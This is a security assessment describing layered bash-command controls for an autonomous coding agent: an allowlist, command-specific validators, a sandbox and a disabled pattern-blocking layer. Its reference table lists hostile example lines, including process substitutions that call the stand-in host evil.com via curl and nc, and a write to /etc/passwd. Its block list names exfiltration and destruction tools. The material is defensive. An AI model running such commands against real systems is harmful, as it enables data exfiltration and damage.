# Security Assessment: Bash Command Validation

This document describes the security model implemented for the autonomous coding agent's bash command execution.

## Threat Model

The autonomous agent can execute bash commands to perform development tasks. Without proper controls, this capability could be exploited to:

1. **Execute arbitrary code** - Running malicious scripts or commands
2. **Escape the sandbox** - Accessing files outside the project directory
3. **Exfiltrate data** - Sending sensitive information to external servers
4. **Modify system state** - Changing permissions, killing processes, etc.

## Security Architecture

The security model uses **defense in depth** with multiple layers:

```
┌─────────────────────────────────────────────────────────────┐
│                    User Request                              │
└─────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────┐
│  Layer 1: Pattern Blocking                                   │
│  - Block subshell/process substitution: $(), ``, <(), >()   │
│  - Block shell redirections: >, >>, 2>, &>                  │
└─────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────┐
│  Layer 2: Command Allowlist                                  │
│  - Only explicitly permitted commands can execute            │
│  - Unknown commands are blocked (fail-safe)                  │
└─────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────┐
│  Layer 3: Command-Specific Validators                        │
│  - pkill: only dev processes (node, npm, vite, next)        │
│  - chmod: only +x mode                                       │
│  - find: block -exec, -execdir, -delete                     │
│  - init.sh: only ./init.sh allowed                          │
└─────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────┐
│  Layer 4: OS-Level Sandbox                                   │
│  - Filesystem access restricted to project directory         │
│  - Provided by Claude Agent SDK sandbox                      │
└─────────────────────────────────────────────────────────────┘
```

## Layer 1: Dangerous Pattern Blocking (DISABLED)

**NOTE:** This layer is currently DISABLED. Subshell and redirection pattern blocking
has been commented out in `security.py` to reduce false positives and improve
agent usability. The OS-level sandbox (Layer 4) provides sufficient protection.

### Blocked Patterns (Reference Only)

The following patterns WOULD be blocked if this layer were enabled:

| Pattern | Example | Risk |
|---------|---------|------|
| `$()` | `echo $(whoami)` | Command substitution executes arbitrary commands |
| Backticks | `` ls `pwd` `` | Legacy command substitution |
| `<()` | `cat <(curl evil.com)` | Process substitution (input) |
| `>()` | `tee >(nc evil.com 1234)` | Process substitution (output) |
| `>` | `echo "x" > /etc/passwd` | Redirect bypasses file write validation |
| `>>` | `cat file >> /tmp/log` | Append redirect |
| `2>` | `cmd 2> /dev/null` | Stderr redirect |
| `&>` | `cmd &> file` | Combined stdout/stderr redirect |

### Why Disabled

Pattern blocking was overly restrictive and blocked legitimate development workflows:
- Saving build logs: `npm run build > build.log`
- Capturing test output: `npm test > results.txt`
- Simple shell operations: `ls `pwd``

Since dangerous commands (`curl`, `wget`, `bash`, `sh`, etc.) are already blocked
by the allowlist (Layer 2), the sandbox (Layer 4) provides adequate protection
for the project directory.

To re-enable this layer, uncomment the pattern checks in `check_dangerous_patterns()`
in `security.py` and update `test_security.py`.

### Implementation (Reference)

```python
DANGEROUS_SHELL_PATTERNS = [
    r"\$\(",      # $(command)
    r"`",         # `command`
    r"<\(",       # <(command)
    r">\(",       # >(command)
]

DANGEROUS_REDIRECTION_PATTERNS = [
    r"(?<![12<>])>",  # > redirect
    r">>",            # >> append
    r"2>",            # stderr redirect
    r"&>",            # combined redirect
]
```

## Layer 2: Command Allowlist

Only commands in `ALLOWED_COMMANDS` can execute. This is a **fail-closed** model - if a command is not explicitly allowed, it is blocked.

### Allowed Commands

| Category | Commands | Notes |
|----------|----------|-------|
| File inspection | `ls`, `cat`, `head`, `tail`, `wc`, `grep`, `find`, `which`, `type`, `file`, `stat`, `diff` | Read-only operations |
| File operations | `cp`, `mv`, `mkdir`, `touch`, `chmod` | `chmod` validated separately |
| Directory | `pwd`, `cd`, `dirname`, `basename` | Navigation only |
| Package managers | `npm`, `npx`, `pnpm`, `yarn`, `bun`, `pip`, `pip3`, `uv` | Essential for development |
| Version control | `git` | All subcommands allowed |
| Build tools | `make`, `cargo`, `go` | Essential for development |
| Process management | `ps`, `sleep`, `pkill` | `pkill` validated separately |
| Utilities | `date`, `true`, `false`, `test`, `[`, `sort`, `uniq`, `tr`, `cut` | No code execution capability |
| Scripts | `init.sh` | Validated separately |

### Explicitly Blocked Commands

| Command | Risk |
|---------|------|
| `bash`, `sh` | Execute arbitrary scripts |
| `python`, `python3`, `node` | Execute arbitrary code via `-c`/`-e` flags |
| `awk`, `sed` | Can execute shell commands via `system()` or `e` flag |
| `xargs` | Executes arbitrary commands from stdin |
| `env` | Can execute arbitrary commands: `env /bin/dangerous` |
| `curl`, `wget` | Network access for data exfiltration |
| `rm` | Destructive file deletion |
| `sudo`, `su` | Privilege escalation |
| `eval`, `exec` | Arbitrary code execution |

## Layer 3: Command-Specific Validators

Certain allowed commands require additional validation:

### `pkill` - Process Killing

Only allows killing development-related processes:

```python
allowed_process_names = {"node", "npm", "npx", "vite", "next"}
```

**Blocked examples:**
- `pkill bash` - Could kill user's shell
- `pkill python` - Could kill system processes
- `pkill chrome` - Outside development scope

### `chmod` - Permission Changes

Only allows making files executable:

```python
# Allowed: +x, u+x, g+x, o+x, a+x, ug+x
re.match(r"^[ugoa]*\+x$", mode)
```

**Blocked examples:**
- `chmod 777 file` - Overly permissive
- `chmod +w file` - Write permission changes
- `chmod -R +x dir/` - Recursive changes

### `find` - File Search

Blocks flags that execute commands:

```python
dangerous_flags = {"-exec", "-execdir", "-ok", "-okdir", "-delete"}
```

**Blocked examples:**
- `find . -exec rm {} \;` - Executes rm on each file
- `find . -delete` - Deletes matching files

### `init.sh` - Script Execution

Only allows executing `./init.sh` or paths ending in `/init.sh`:

```python
if script == "./init.sh" or script.endswith("/init.sh"):
    return True
```

## Accepted Risks

The following risks are **accepted** because they are essential for the agent's functionality:

### Package Managers

`npm`, `pnpm`, `yarn`, `pip`, etc. can execute arbitrary code via:
- `package.json` scripts (`postinstall`, `prepare`, etc.)
- `setup.py` (Python packages)
- Downloaded package code

**Mitigation:** OS-level sandbox restricts filesystem access to project directory.

### Build Tools

`make`, `cargo`, `go` can execute arbitrary code via:
- `Makefile` targets
- `build.rs` (Rust build scripts)
- `//go:generate` directives

**Mitigation:** OS-level sandbox restricts filesystem access to project directory.

### Git Hooks

Git commands can trigger hooks in `.git/hooks/` which execute shell scripts.

**Mitigation:** 
- Hooks only exist if the user created them or cloned a repo with hooks
- OS-level sandbox restricts what hooks can access

## Test Coverage

The security model is validated by comprehensive tests in `tests/test_security.py`:

| Test Category | Coverage |
|---------------|----------|
| Pattern blocking | **DISABLED** - See note in Layer 1 |
| Command allowlist | Allowed commands pass, blocked commands fail |
| `pkill` validation | Dev processes allowed, others blocked |
| `chmod` validation | `+x` modes allowed, numeric modes blocked |
| `find` validation | `-exec`, `-delete` blocked |
| `init.sh` validation | Only `./init.sh` allowed |
| Chained commands | `&&`, `\|\|`, `;` properly validated |
| Piped commands | Each command in pipeline validated |

## Future Considerations

1. **Git hook blocking** - Consider blocking `git init` and `git clone` to prevent hook creation, or validate `.git/hooks/` contents.

2. **TOCTOU in path validation** - The file tools validate paths before operations, but a race condition could theoretically occur. Consider using file descriptors.

3. **Rate limiting** - No limit on rapid tool invocations. Consider adding throttling for resource protection.

## Changelog

| Date | Change |
|------|--------|
| 2026-01-01 | Initial implementation with pattern blocking, allowlist, and validators |
| 2026-01-01 | Removed `bash`, `sh`, `python`, `node`, `awk`, `xargs`, `env` from allowlist |
| 2026-01-01 | Added `find -exec` validation |
| 2026-01-01 | Added redirection blocking |
| 2026-01-02 | **DISABLED** subshell and redirection pattern blocking - sandbox provides sufficient protection |
